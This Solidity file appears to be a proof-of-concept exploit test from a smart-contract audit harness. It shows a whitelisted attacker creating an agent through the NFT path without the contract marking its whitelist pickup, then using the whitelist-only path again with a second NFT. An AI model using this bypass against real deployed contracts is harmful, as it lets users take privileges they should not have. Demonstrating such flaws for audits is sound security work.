// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L15_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker = address(0xA11CE0);

    bytes32 internal constant PROJECT_1 = keccak256("project-1");
    bytes32 internal constant PROJECT_2 = keccak256("project-2");
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER = "https://app.crestal.network";

    function _setup() private {
        nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
    }

    function _status(address user) private view returns (uint8) {
        return uint8(blueprint.whitelistUsers(user));
    }

    function exploit() internal override {
        _setup();

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PROJECT_1,
            PROPOSAL,
            address(0),
            SERVER,
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserUsesNFTpath", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Whitelist status must remain Issued (1), not Pickup (2).
        assertEq(_status(attacker), 1, "whitelist status changed");

        // Attacker can still use the whitelist-only path with a second NFT.
        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(PROJECT_2, PROPOSAL, address(0), SERVER, 2);

        assertEq(_status(attacker), 2, "whitelist path did not mark pickup");
    }
}
